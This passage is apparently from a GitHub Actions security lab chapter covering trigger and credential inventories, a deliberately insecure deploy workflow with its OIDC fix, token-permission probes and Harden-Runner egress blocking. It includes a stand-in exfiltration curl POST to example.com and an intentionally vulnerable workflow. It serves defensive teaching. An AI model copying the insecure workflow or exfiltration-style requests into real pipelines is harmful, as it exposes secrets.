bookstore-pipeline-check.yml: pull_request workflow_dispatch 
bookstore-pipeline.yml: workflow_call 
bookstore-release.yml: workflow_dispatch 
docs.yml: schedule workflow_dispatch push pull_request 
example-trees-check.yml: schedule pull_request workflow_dispatch 
lab-18-08-runner-side.yml: push workflow_dispatch 
lab-on-runner.yml: workflow_dispatch 
link-check.yml: schedule workflow_dispatch pull_request 
secret-scan.yml: pull_request push schedule workflow_dispatch 
security-gates.yml: pull_request push workflow_dispatch 
security-scan.yml: schedule workflow_dispatch push pull_request 
```

```bash
grep -l -E '^  (pull_request_target|workflow_run|issue_comment):' .github/workflows/*.yml || echo none
```

<!-- gate: output -->

```text
none
```

<!-- gate: output -->

```text
CHECK ok: no workflow of this repository uses pull_request_target, workflow_run or issue_comment
```

None of the eleven workflows uses `pull_request_target`, `workflow_run` or
`issue_comment`. A `pull_request_target` workflow runs in the context of the
base repository and its `GITHUB_TOKEN` gets read and write permission, even
for a pull request from a public fork. A `workflow_run` workflow can reach
secrets and a write token after another workflow has finished, even if the one
that triggered it could not. The check also looks for `issue_comment`, which
this chapter neither runs nor sources beyond that check. The [events
reference][events] and the [securely using pull_request_target
guide][securely-prt] set out the details.

GitHub's default policy also blocks `pull_request_target` for public
repositories from 2026-12-02, unless an event policy allows it. Private and
internal repositories are not affected. The policy settings are covered in
[18.09](09-runners-and-repository-governance.md).

The check reads the text of each file for a key at the start of a line. It
does not resolve reusable workflows or follow a trigger into another file. It
also matches only the block form of `on:`. A single-line `on: pull_request_target`,
a list such as `on: [push, workflow_run]` or a flow map is not seen. Every
file in this repository uses the block form, so the result here holds, but
pair the check with zizmor's `dangerous-triggers` audit, which parses the YAML.
A grep for `^on:[[:space:]]*[^[:space:]]` finds the files that use another
form. The
list includes this lab's own runner-side workflow, which runs on a push to the
lab branch and by hand.

#### Step 21: the credentials this repository's workflows reach

The inventory is a short script that the lab writes. It reads each workflow
file and prints one line per credential it can reach: where, what, and how long
it lives. A `secrets.NAME` reference is `LONG-LIVED` unless the name is
`GITHUB_TOKEN`, an `id-token: write` line is an OIDC token that is minted per
run, and `secrets: inherit` is `LONG-LIVED` because it passes every secret of
the caller. Comment lines are skipped.

```bash
#!/usr/bin/env bash
# usage: inventory.sh WORKFLOW-DIR
# One line per credential a workflow can reach: where, what, how long it lives.
for f in "$1"/*.yml; do
  b=$(basename "$f")
  awk -v b="$b" '
    /^[[:space:]]*#/ { next }
    { line = $0
      while (match(line, /secrets\.[A-Za-z0-9_]+/)) {
        pre = (RSTART > 1) ? substr(line, RSTART - 1, 1) : " "
        name = substr(line, RSTART + 8, RLENGTH - 8)
        if (pre != ".") {
          if (name == "GITHUB_TOKEN") printf "%s:%d %s short-lived: ends with the job\n", b, NR, name
          else printf "%s:%d %s LONG-LIVED: stored until someone rotates it\n", b, NR, name
        }
        line = substr(line, RSTART + RLENGTH)
      }
      if ($0 ~ /id-token: write/) printf "%s:%d OIDC token short-lived: minted per run\n", b, NR
      if ($0 ~ /secrets: inherit/) printf "%s:%d inherit LONG-LIVED: every secret of the caller\n", b, NR
    }' "$f"
done
```

The lab runs it over this repository's workflow directory and counts the
lines by kind.

```bash
"$work/inventory.sh" .github/workflows | sed -E 's/^[^ ]+ //' | sort | uniq -c
```

<!-- gate: output -->

```text
      1 GITHUB_TOKEN short-lived: ends with the job
      4 OIDC token short-lived: minted per run
```

```bash
"$work/inventory.sh" .github/workflows | grep -c LONG-LIVED
```

<!-- gate: output -->

```text
0
```

<!-- gate: output -->

```text
CHECK ok: this repository stores no long-lived credential for its workflows
```

The inventory finds one use of `GITHUB_TOKEN`, which ends when its job ends,
and four `id-token: write` grants, each of which mints an OIDC token per run.
It finds no stored credential. A stored credential is any reference the
inventory marks LONG-LIVED: a secret that stays valid until someone rotates
it.

The inventory has a clear limit. It reads the workflow text only, and it
counts `secrets.NAME` references, so a `github.token` reference, as in the
runner-side workflow of Part 5, is not in its count. Repository and
organization secrets are not in that text, and a stale personal access token
is not visible from a file. Those need the API with admin rights, which [18.09](09-runners-and-repository-governance.md) and
[18.10](10-secrets-practice-and-leak-response.md) cover. OWASP
asks for the full map in CICD-SEC-2 and CICD-SEC-6, and this inventory is a
part of it.

#### Step 22: a legacy deploy workflow, with stored cloud keys

A check that reports zero is only useful if it reports one when a key is
stored. The lab runs the same inventory on a legacy deploy workflow,
`legacy/.github/workflows/deploy.yml`, which is vulnerable on purpose. It
stores two cloud keys in secrets, checks out with a personal access token,
leaves every action unpinned, and passes every secret to a called workflow.

```yaml
# INSECURE ON PURPOSE: stored cloud keys, a PAT checkout, unpinned actions and secrets: inherit. Lab only.
name: deploy
on:
  push:
    branches: [main]
jobs:
  deploy:
    runs-on: ubuntu-latest
    env:
      AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
      AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
    steps:
      - uses: actions/checkout@v4
        with:
          token: ${{ secrets.DEPLOY_PAT }}
      - run: ./deploy.sh
  call:
    uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@main
    with:
      service: catalog
    secrets: inherit
```

```bash
./inventory.sh legacy/.github/workflows
```

<!-- gate: output -->

```text
deploy.yml:9 AWS_ACCESS_KEY_ID LONG-LIVED: stored until someone rotates it
deploy.yml:10 AWS_SECRET_ACCESS_KEY LONG-LIVED: stored until someone rotates it
deploy.yml:14 DEPLOY_PAT LONG-LIVED: stored until someone rotates it
deploy.yml:20 inherit LONG-LIVED: every secret of the caller
```

```bash
zizmor --offline --no-progress --color never --format plain legacy/.github/workflows/deploy.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
warning[artipacked]: credential persistence through GitHub Actions artifacts
warning[excessive-permissions]: overly broad permissions
warning[excessive-permissions]: overly broad permissions
warning[excessive-permissions]: overly broad permissions
error[unpinned-uses]: unpinned action reference
error[unpinned-uses]: unpinned action reference
warning[secrets-inherit]: secrets unconditionally inherited by called workflow
12 findings (5 suppressed, 1 unsafe fixes): 0 informational, 0 low, 5 medium, 2 high
```

<!-- gate: output -->

```text
CHECK ok: the inventory lists the stored keys and the inherit
```

The inventory finds four LONG-LIVED lines, and the lab's check counts exactly
four. Two are the AWS keys, one is a
personal access token named `DEPLOY_PAT`, and the fourth is `secrets:
inherit`, which hands the called workflow every secret of the caller. The
`inherit` line is the one to read twice: it is not a key, but it widens every
key above it.

zizmor reports 12 findings. Five of them are suppressed by its default
persona, so the seven lines above are the ones it shows by default. The
[zizmor usage guide](https://docs.zizmor.sh/usage/) describes personas. The
seven shown findings are artipacked, three excessive-permissions, two
unpinned-uses and secrets-inherit. Each one is a separate fix: the checkout
should not persist credentials, the permissions should be narrowed, the
actions should be pinned, and the inherit should become named secrets.

The zizmor audit list and descriptions are in the [zizmor audits
reference](https://docs.zizmor.sh/audits/).

#### Step 23: the same job on OIDC, and the check that no stored key is left

The fixed file moves the same job to OIDC. It runs in a GitHub environment,
requests `id-token: write` for this job only, checks out with
`persist-credentials: false`, pins both actions by commit SHA with the release
in a comment, and reads the role from a repository variable, not from a
secret. `persist-credentials: false` stops checkout from leaving the job token
in `.git/config`, where a later step or an uploaded artifact could read it:

```yaml
name: deploy
on:
  push:
    branches: [main]
permissions: {}
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: aws-actions/configure-aws-credentials@e1253824e5c10ff9df46874f81ed3ec929e19cfd # v6.3.0
        with:
          role-to-assume: ${{ vars.DEPLOY_ROLE_ARN }}
          aws-region: us-east-1
      - run: ./deploy.sh
```

The inventory runs on it next.

```bash
./inventory.sh fixed/.github/workflows
```

<!-- gate: output -->

```text
deploy.yml:12 OIDC token short-lived: minted per run
```

```bash
./inventory.sh fixed/.github/workflows | grep -c LONG-LIVED
```

<!-- gate: output -->

```text
0
```

<!-- gate: output -->

```text
CHECK ok: after the move no stored credential is left
```

The inventory finds the one OIDC grant, on line 12, and no stored key. The
environment's required reviewers are a GitHub setting, and the trust between
the cloud account and this repository is set on the cloud side. Neither is in
the workflow text, so the inventory cannot check them.

Read the two results together. The legacy file had four stored credentials and
the fixed file has none. Neither result says that the cloud role is scoped
correctly. That is a question for the cloud side, and the same inventory
cannot answer it.

Part 3 and Part 4 use the same habit. Each claim about a pipeline is a check
that a machine can run, and each check reads the file at the commit under
test. A check that reads the template's own text can show that a switch
exists. It cannot show that the switch is justified. The owner and date on
each exception do that, and the review that reads them is a human step.

### Part 5: on GitHub, token limits and Harden-Runner in block mode

The generic lab job cannot test the two controls in this part. It is
[`lab-on-runner.yml`][runner-wf], which runs the lab script on a runner with no
cluster. It holds no token that can write, so it cannot show what a token may
do. It also cannot change its own Harden-Runner mode, so it cannot show block
mode. A second workflow, [`lab-18-08-runner-side.yml`][runner-side-wf], does
both. It runs on a push that changes that file on the lab branch, and by hand
once the file is on the default branch. It touches only this repository, it
holds no stored secret, and it creates one branch ref and deletes it.

The outputs below ran on GitHub, in [run 48690953489][runner-run] at commit
`4c751b5800d6d46645fdc459ef8c931bb4ee7adc`. The transcript appends them after
its own header, taken from that run's log with the log's timestamp prefix
removed. The last line of the transcript, the Harden-Runner agent's own log
line, is unedited and keeps its timestamp. The jobs ran three times in all.
The first run failed at step 7, because `bash -e` stopped on curl's exit code,
and the third is the one quoted. None of this ran under act. The numbered
steps in this part are the workflow's own, and they are not the lab script's
steps 1 to 23.

#### Token limits: runner-side steps 1 to 4

Three jobs make the same request: create a branch ref through the REST API with
the job's `GITHUB_TOKEN`. Only the `permissions` block differs. The jobs are
`token-none` with `permissions: {}`, `token-read` with `contents: read`, and
`token-write` with `contents: write`. This is the `token-write` job in full.
The other two have the same step with a different `permissions` block, and
they leave out the delete.

```yaml
# lab-18-08-runner-side.yml, one job from the jobs: map
  token-write:
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - name: Probe the token
        env:
          AUTH: "Authorization: Bearer ${{ github.token }}"
          PROBE: token-write
        run: |
          set +e
          run() { local l; while IFS= read -r l; do [ -z "$l" ] && continue; printf '$ %s\n' "$l"; eval "$l" </dev/null 2>&1; done; echo; }
          echo '## runner side, step 3: permissions: contents: write (deliberate: the grant this chapter argues against)'
          run <<'CMD'
          ref="refs/heads/lab-18-08-probe-$PROBE"
          curl -sS -o body.json -D headers.txt -w 'POST git/refs: HTTP %{http_code}\n' -X POST -H "$AUTH" -H 'Accept: application/vnd.github+json' "https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs" -d "{\"ref\":\"$ref\",\"sha\":\"$GITHUB_SHA\"}"
          jq -r '.ref' body.json
          CMD
          echo '## runner side, step 4: the same job removes the ref it made'
          run <<'CMD'
          curl -sS -o /dev/null -w 'DELETE git/refs: HTTP %{http_code}\n' -X DELETE -H "$AUTH" -H 'Accept: application/vnd.github+json' "https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs/heads/lab-18-08-probe-$PROBE"
          CMD

```

The token reaches the job through `github.token`, in an `env:` entry, not by
pasting an expression into the script. The `run()` helper prints each command
before its output, which is why the transcript shows the commands. The job
creates a ref at the commit that triggered the run, and the write job removes
it in step 4.

Step 1, `permissions: {}`:

<!-- gate: output -->

```text
POST git/refs: HTTP 403
# ...
Resource not accessible by integration
# ...
x-accepted-github-permissions: contents=write; contents=write,workflows=write
```

Step 2, `permissions: contents: read`:

<!-- gate: output -->

```text
POST git/refs: HTTP 403
# ...
Resource not accessible by integration
# ...
x-accepted-github-permissions: contents=write; contents=write,workflows=write
```

Step 3, `permissions: contents: write` (deliberate: the grant this chapter
argues against):

<!-- gate: output -->

```text
POST git/refs: HTTP 201
# ...
refs/heads/lab-18-08-probe-token-write
```

Step 4, the same job removes the ref it made:

<!-- gate: output -->

```text
DELETE git/refs: HTTP 204
```

The first two jobs were refused with HTTP 403. The body said
`Resource not accessible by integration`, which the
[REST troubleshooting page][rest-trouble] gives as the message for a token with
too few permissions. The `x-accepted-github-permissions` header names the
permissions the endpoint accepts, here `contents=write` or
`contents=write,workflows=write`. The job with `contents: write` got 201, and
the same job then deleted the ref with 204. The same three results came back in
all three runs of the workflow.

The GitHub docs give the rules behind these results, on the
[workflow syntax page][wf-syntax-perms].

- The `permissions` key takes `read`, `write` or `none` for each scope. Once a
  block names any scope, each scope it leaves out is set to `none`, and
  `permissions: {}` turns all of them off.
- The token starts from the repository, organization or enterprise default,
  and the workflow-level and job-level blocks then narrow or set it.
- A `pull_request_target` workflow gets a read/write token, even when the pull
  request comes from a public fork.
- A called reusable workflow can keep or reduce the caller's token
  permissions, but it cannot raise them ([reuse workflows][reuse]).

Name the scopes a job uses, and no others. A job that only reads files needs
`contents: read`. A job that creates a ref needs `contents: write`, and the
grant belongs on that job alone:

```yaml
permissions: {}
jobs:
  publish:
    runs-on: ubuntu-latest
    permissions:
      contents: write
```

Step 3 is the deliberate one. It is the grant this chapter argues against: a
write scope on a job that has no reason to write. Give the write scope only to
the job that writes, and only for the time it writes.

The reusable workflow ceiling and the `startup_failure` run status are covered
in [chapter 07.03][r01]. Whether a fork pull request can receive a write token,
and who must approve its runs, is a repository and organization setting.
Chapter [18.09](09-runners-and-repository-governance.md) covers those settings.

#### Harden-Runner in block mode: runner-side steps 5 to 7

Harden-Runner records and controls a job's outbound calls. Its `egress-policy`
input is `audit` or `block`. In `audit`, calls go out, except that
StepSecurity's global list of known-malicious domains and IPs is enforced in
both modes. In `block`, any call not on `allowed-endpoints` is stopped, at the
DNS, HTTPS and network layers
([action.yml][hr-action], [README][harden-readme]). The action's own default is
`block`, so set `egress-policy` on purpose. `allowed-endpoints` takes
`host:port` entries, written as a folded block. The StepSecurity guide for a
blocked endpoint gives the order to follow: start in audit mode to find the
endpoints a job needs, then switch to block with a list
([guide][hr-fix-blocked]). This part does not show the insights page where the
audit results appear.

The workflow pins Harden-Runner v2.22.2 by commit SHA
`dc2769abcc0fcfbadfc1df54081c1608579ef6b2`, the pin this repository uses. The
[releases page][hr-releases] lists v2.24.0 as the latest release on 2026-12-02,
so check the pin before you copy it. These are the two jobs, as they ran. The
only difference is the `egress-policy`, the allow list and the extra step.

```yaml
# lab-18-08-runner-side.yml, two jobs from the jobs: map
  egress-audit:
    runs-on: ubuntu-latest
    permissions: {}
    steps:
      - uses: step-security/harden-runner@dc2769abcc0fcfbadfc1df54081c1608579ef6b2 # v2.22.2
        with:
          egress-policy: audit
      - name: Send a request to a host the workflow never listed
        run: |
          set +e
          run() { local l; while IFS= read -r l; do [ -z "$l" ] && continue; printf '$ %s\n' "$l"; eval "$l" </dev/null 2>&1; done; echo; }
          echo '## runner side, step 5: Harden-Runner in audit mode (deliberate: a stand-in for exfiltration)'
          run <<'CMD'
          curl -sS --max-time 20 -o /dev/null -w 'example.com: HTTP %{http_code}\n' -X POST -d 'token=not-a-secret' https://example.com/collect; echo "curl exit=$?"
          CMD

  egress-block:
    runs-on: ubuntu-latest
    permissions: {}
    steps:
      - uses: step-security/harden-runner@dc2769abcc0fcfbadfc1df54081c1608579ef6b2 # v2.22.2
        with:
          egress-policy: block
          allowed-endpoints: >
            api.github.com:443
      - name: Call an allowed endpoint
        run: |
          set +e
          run() { local l; while IFS= read -r l; do [ -z "$l" ] && continue; printf '$ %s\n' "$l"; eval "$l" </dev/null 2>&1; done; echo; }
          echo '## runner side, step 6: Harden-Runner in block mode, an endpoint on the list'
          run <<'CMD'
          curl -sS --max-time 20 -o /dev/null -w 'api.github.com: HTTP %{http_code}\n' https://api.github.com/zen; echo "curl exit=$?"
          CMD
      - name: Send a request to a host the workflow never listed
        run: |
          set +e
          run() { local l; while IFS= read -r l; do [ -z "$l" ] && continue; printf '$ %s\n' "$l"; eval "$l" </dev/null 2>&1; done; echo; }
          echo '## runner side, step 7: the same request as step 5, now in block mode (deliberate)'
          run <<'CMD'
          curl -sS --max-time 20 -o /dev/null -w 'example.com: HTTP %{http_code}\n' -X POST -d 'token=not-a-secret' https://example.com/collect; echo "curl exit=$?"
          CMD
```

**Step 5, audit mode (deliberate: a stand-in for exfiltration).** The body of
the request is a placeholder, `token=not-a-secret`. No real secret is sent.

<!-- gate: output -->

```text
example.com: HTTP 405
curl exit=0
```

In audit mode the POST reached the server, which answered 405. Audit lets the
call out. That is the point of step 5: the same request in block mode is what
step 7 tests.

**Step 6, block mode, with `api.github.com:443` on the list.** An allowed
endpoint still works.

<!-- gate: output -->

```text
api.github.com: HTTP 200
curl exit=0
```

**Step 7, the same request as step 5, now in block mode (deliberate).**

<!-- gate: output -->

```text
curl: (28) Connection timed out after 20002 milliseconds
example.com: HTTP 000
curl exit=28
# ...
Fri, 11 Dec 2026 01:35:27 GMT:domain not allowed: example.com.
```

The call was blocked. In the quoted run it timed out after 20002 milliseconds,
and curl exited 28. In the first run of this workflow
([run 48688656126][runner-run1]) the same request failed at once, with
`Failed to connect to example.com port 443 after 1 ms` and curl exit 7. The
failure mode varies, so do not expect one message, and do not write one into a
runbook. The line that matters is the agent's own, from the job's post step. It
names the host it refused.

An allowed endpoint is still a way out. The rule is per host and port, so a
host on the list can still receive data from a job. Keep the list short. The
agent's log for the quoted run also records that it added the Actions cache
host to `allowed-endpoints` by itself, so read the policy a job ends with, not
only the one you wrote.

The guide's own pipeline still runs Harden-Runner in audit mode, as
[07.03][r01] says. The block-mode job above is a separate workflow, and nothing
in this chapter turns block mode on for the guide's pipeline.

### Cited, not run

The items below are part of the chapter's scope, and the lab did not run them.
Each has its source, and the chapter shows no output for it.

- **Direct poisoned pipeline execution as GitHub runs it.** The lab ran the
  indirect form, a Makefile. It did not run GitHub choosing the pull request's
  own copy of the workflow file. See OWASP [CICD-SEC-4][sec4] and the
  [events reference][events].
- **GitHub's fork rules.** A fork's `pull_request` run gets no secrets and a
  read-only token, and a `pull_request_target` run gets a read/write token. act
  ignores job permissions, so the lab only cites the rules. See the events
  reference, the [permissions section][wf-syntax-perms] of the workflow syntax
  page, and act's [unsupported features][act-unsupported].
- **`actions/checkout` v7 refusing fork pull request code** in
  `pull_request_target` and `workflow_run`, with the `allow-unsafe-pr-checkout`
  opt-out. Do not set it. The guard covers fork pull request refs only. It does
  not cover `git fetch`, `gh pr checkout`, unrelated repositories or downloaded
  artifacts. The lab's `git clone` runs outside the action, so the guard would
  not apply to it even on GitHub. See the [2026-06-18 changelog][cl-checkout]
  and [securely using pull_request_target][securely-prt].
- **The default block of `pull_request_target`** in public repositories from
  2026-12-02, and workflow execution protections, generally available from
  2026-09-17. This repository's policy state was not queried. See the
  [2026-11-02 changelog][cl-prt] and the [2026-09-17 changelog][cl-protect].
- **A real fork pull request, and a real artifact download in a `workflow_run`
  run.** The lab placed the artifact file itself. The Security Lab article
  describes the split and says "Artifacts resulting from untrusted PR data are
  themselves untrusted." See [Preventing pwn requests][pwn-requests].
- **Dependabot bumping a pinned remote reusable-workflow caller.** A `sed`
  stood in for it. The [supported ecosystems page][dependabot] covers the
  GitHub repository syntax and the version comment on a pin, and is silent on
  remote reusable workflows.
- **Workflow dependency lockfiles (`gh actions-lock`) and immutable releases.**
  The lockfile does not cover reusable workflow calls, and the template
  repository's releases were not made immutable. See [workflow dependency
  lockfiles][lockfile] and [immutable releases][immutable].
- **CI/CD Goat.** A deliberately vulnerable CI/CD environment of Docker
  containers, started with `docker compose`, with eleven challenges that map
  to the OWASP risks. It is cited for practice outside this guide, and the lab
  did not run it. See the [project][cicd-goat].
- **Organization and repository Actions policy settings, fork-approval settings
  and rulesets.** Approval of workflow runs from forks is configurable at
  repository, organization and enterprise level, per
  [GitHub's documentation][fork-approval]. This chapter did not read the
  setting names, and [18.09](09-runners-and-repository-governance.md) owns them.

## How it works under the hood

**How a `run:` step is built.** A `run:` step is not run as YAML. The runner
first evaluates each `${{ }}` expression and substitutes the result into the
text of a temporary shell script, then runs that script. The substitution
happens before the shell reads anything, so a value that carries shell syntax
becomes shell syntax ([GitHub on script injections][script-inj]). In step 4
the title closed the quote of the `echo` argument, and the `;` began a second
command. The job succeeded, and the log looked clean, because the second
command wrote to a file.

**Why an environment variable is data.** In the `env:` fix, the expression
sits in the `env:` block, where it only sets a variable. The script text is
`echo "Triaging $PR_TITLE"`, and it holds no characters from the title, so
script generation has nothing to substitute. The shell expands the variable at
run time as one quoted word, so a quote or a semicolon in it is an ordinary
character. GitHub describes the pattern as an intermediate environment
variable that "doesn't interact with the script generation process", and
prefers a JavaScript action that takes the value as an argument
([secure use][secure-use]).

**Which contexts carry stranger text.** GitHub says that context values whose
names typically end in `body`, `default_branch`, `email`, `head_ref`, `label`,
`message`, `name`, `page_name`, `ref` or `title` can carry attacker input, and
that branch names and email addresses can carry malicious input
([script injections][script-inj]). Step 5 showed a branch name that git
accepts with a quote, a `printenv`, a redirect and `${IFS}` in it. Treat the
list as a prompt to look, not a complete list.

**Why masking is not a control.** GitHub says automatic redaction is not
guaranteed, and it works on exact values of the secret in the log. It does not
reach a file that an injected command writes, which is where step 4 put the
token. GitHub's advice is to avoid structured data as a single secret, to
register derived values as secrets, and to remove secrets a job does not need
([secure use][secure-use]).

**How `pull_request_target` picks its file and its ref.** A
`pull_request_target` run takes its workflow file from the default branch of
the base repository, and `GITHUB_SHA` and `GITHUB_REF` are the default branch
([events reference][events]). A checkout with no `ref` also reads the default
branch. The workflow file is therefore trusted, and the bug is a later step
that puts the fork's files on disk and runs something from them. In step 9 that
was `make test` running a Makefile the pull request had changed. The docs
list `git fetch`, `gh pr checkout` and a downloaded fork artifact that is then
run as other vulnerable shapes ([securely using
pull_request_target][securely-prt]).

**How `workflow_run` differs.** A `workflow_run` workflow only triggers if its
file is on the default branch, and the run it starts can access secrets and a
write token even when the triggering run could not. Its `conclusion` and `id`
fields are what a workflow branches on and fetches artifacts with
([events reference][events]). That is why the privileged half of the split
treats the artifact as data: Security Lab says that running binaries from the
artifact in the privileged context is a vulnerability, and that what the
workflow reads has to be validated ([Preventing pwn requests][pwn-requests]).

**What act does in host mode.** With `-P ubuntu-latest=-self-hosted`, act runs
each step as a process on the host, with no container. It does expand
`${{ }}` into a script the way the runner does, which is why the injection
runs for real. It leaves out the runner's job model. act ignores
`job.permissions`, `job.environment` and `concurrency`, and its `github`
context is incomplete ([act, not supported][act-unsupported]). A passing act
run shows that an injection happens for the values given. It does not show the
token scope, the environment gate or any fork rule.

**Why a reusable workflow's token only shrinks.** A called workflow's token
permissions can be maintained or reduced from the caller's, and never raised,
and nested workflows follow the same rule ([reuse workflows][reuse]). A caller
that grants `contents: read` cannot make the called workflow write.

**Why a SHA names code and a tag names a pointer.** A full commit SHA names one
commit. A tag or a branch is a pointer, and a pointer can move or be deleted.
GitHub's advice is to pin to a full-length commit SHA that comes from the
action's own repository, and it says the same principles apply to reusable
workflows ([secure use][secure-use]). The version in the comment is for people,
and no tool in this lab checks that it matches the SHA.

**How Harden-Runner works.** Its agent runs on the job's machine and watches
outbound calls at the DNS, HTTPS and network layers. In `egress-policy: block`
it allows only the endpoints in `allowed-endpoints`, and three StepSecurity
endpoints are allowed automatically. StepSecurity's global block list of
known-malicious domains and IPs is enforced even in `audit` mode
([Harden-Runner docs][harden-runner], [README][harden-readme]). In the quoted
block-mode job, the GitHub API host on the list answered, and a POST to a host
off the list did not connect. The failure message varied between runs.

## Production notes

> **In production:** GitHub blocks `pull_request_target` by default for
> public repositories that have no applicable Actions event policy, from
> 2026-12-02. The change was first planned for 2026-11-02, and brownouts
> ran on 2026-11-09 and 2026-11-16. Private and internal repositories are
> not affected. If a workflow still needs the event, allow it with a
> policy scoped to that workflow file. The setting names are owned by [18.09](09-runners-and-repository-governance.md).

> **In production:** put every workflow file under CODEOWNERS. A change to
> `.github/workflows/` decides what every later run can do. Require a
> security reviewer on that path, and on the pinned templates it calls.
> The [pipeline chapter, 15.02][r04] covers CODEOWNERS for the
> application side.

> **In production:** require reviewers on the environment that holds the
> OIDC role. The role a deploy step assumes is the one credential that
> reaches the cloud. Put it behind a protected environment, so an
> unapproved job cannot request the token. The lab's inventory found four
> OIDC grants and no stored key in this repository's workflows, which is the
> shape to keep.

> **In production:** bump a pinned template by pull request, and lint the
> bump. In the lab the bump changed the SHA and the comment together, and
> `actionlint` refused it while the caller still passed an input the new
> release had removed. `actionlint` reads only same-repository workflows, so a
> bump pull request for a remote pin needs a CI step that fetches the new
> release's workflow file at the new SHA into `.github/workflows/` and rewrites
> `uses:` to the `./` path (the lab's step 17 trick) before linting. Otherwise
> `actionlint` will not see a removed input. Run both linters on the caller in
> the bump's pull request.

> **In production:** protect release tags, and consider immutable releases.
> A moved tag changes what every caller on a tag runs. Protect the tags of any
> release that other repositories call. An [immutable release][immutable]
> keeps the tag and assets fixed after publication, stops the tag being deleted
> while the release exists, and creates an attestation. Callers pinned by SHA
> do not depend on either.

> **In production:** start Harden-Runner in `audit` mode, record the
> endpoints the job reaches, then switch to `block` with that list as
> `allowed-endpoints`. Review the list the way you review a pinned SHA, and
> keep it short, because an allowed endpoint is still a way out. The global
> block list applies in audit mode too, and it does not replace your own allow
> list.

> **In production:** a `workflow_run` workflow gets secrets. Give it
> `permissions: {}` at the top and one grant per job. Read its artifact as
> data: check the shape, and never run a binary from it in the privileged
> context. Self-hosted and ephemeral runners are covered in [18.09](09-runners-and-repository-governance.md).

## Quick Reference

The env pattern. A value from the event goes into `env:`, and the script
reads it as a quoted variable:

```yaml
name: triage
on:
  pull_request:
    types: [opened]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - name: Greet the author
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: echo "Triaging $PR_TITLE"
```

The split, unprivileged half. It runs on `pull_request` with no secret and
saves its result:

```yaml
name: ci
on:
  pull_request:
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Test the change
        run: make test
      - name: Record the pull request number
        env:
          PR_NUMBER: ${{ github.event.pull_request.number }}
        run: echo "$PR_NUMBER" > pr-number.txt
      - uses: actions/upload-artifact@<sha> # vX.Y.Z
        with:
          name: pr-number
          path: pr-number.txt
```

The split, privileged half. It runs on `workflow_run`, reads the artifact
as one value, and rejects anything that is not an integer. The lab ran this
logic from a placed file. The download step and its `actions: read` grant come
from the [download-artifact README][download-artifact], and the lab did not run
them:

```yaml
name: report
on:
  workflow_run:
    workflows: ["ci"]
    types: [completed]
permissions: {}
jobs:
  comment:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    permissions:
      actions: read          # to download an artifact from another run
      pull-requests: write
    steps:
      - name: Download the artifact
        uses: actions/download-artifact@<sha> # vX.Y.Z
        with:
          name: pr-number
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ secrets.GITHUB_TOKEN }}
      - name: Read the pull request number
        id: read
        run: |
          n=$(head -c 20 pr-number.txt)
          case "$n" in
            ''|*[!0-9]*) echo "rejected: not an integer"; exit 1 ;;
          esac
          echo "pr=$n" >> "$GITHUB_OUTPUT"
      - name: Comment on the pull request
        env:
          PR: ${{ steps.read.outputs.pr }}
        run: echo "would comment on pull request $PR"
```

The token form. Start from nothing and grant one scope in the job that
needs it:

```yaml
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
```

The pinned caller. The version goes in the comment, and the SHA is the pin.
The `<sha>` is a full 40-character commit of the template repository:

```yaml
jobs:
  pipeline:
    uses: owner/repo/.github/workflows/x.yml@<sha> # vX.Y.Z
    with:
      service: catalog
```

The Harden-Runner block. Start in `audit` to record endpoints, then
switch to `block`, with each endpoint as `host:port`:

```yaml
steps:
  - name: Harden the runner
    uses: step-security/harden-runner@dc2769abcc0fcfbadfc1df54081c1608579ef6b2 # v2.22.2
    with:
      egress-policy: block
      allowed-endpoints: >
        api.github.com:443
```

The linters, with color off so a grep on the start of a line matches
in CI:

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/triage-fixed.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
actionlint -shellcheck= -pyflakes= .github/workflows/triage-fixed.yml; echo "actionlint exit=$?"
```

The inventory one-liners. The first lists each workflow's triggers, and the
second finds the three risky events. Both match only the block form of `on:`,
so pair them with zizmor's `dangerous-triggers` audit, which parses the YAML:

```bash
for f in .github/workflows/*.yml; do printf '%s: ' "$(basename "$f")"; awk '/^on:/{o=1;next} o&&/^[a-z]/{exit} o&&/^  [a-z_]+:/{gsub(/[:{} ]/,"");printf "%s ",$0}' "$f"; echo; done
grep -l -E '^  (pull_request_target|workflow_run|issue_comment):' .github/workflows/*.yml || echo none
```

The checklist, for each workflow a change touches:

1. No `${{ }}` in a `run:` line for a value a stranger can type. Use `env:`.
2. `permissions: {}` at the top, with a grant in each job that needs one.
3. No checkout or run of pull request head code under `pull_request_target`
   or `workflow_run`.
4. Every action and reusable workflow pinned to a full SHA, version in a
   comment.
5. A `workflow_run` half reads its artifact as data and never runs it.
6. The file sits under CODEOWNERS, and each linter finding has a recorded
   reason.

## Test your understanding

> Try each before opening the answer drawer.

1. The title exploit wrote the secret to a file. Why is automatic masking
   not the control to rely on?

    <details><summary>Show answer</summary>

    Masking hides exact values in the log lines the runner prints. It does
    not follow the value into a file the injected command writes, and the
    docs say automatic redaction is not guaranteed. Step 4 shows the raw
    token in the file. Keep the value out of the script text and keep
    secrets away from steps that run untrusted input.

    </details>

2. After step 6, the same hostile title is printed and writes nothing.
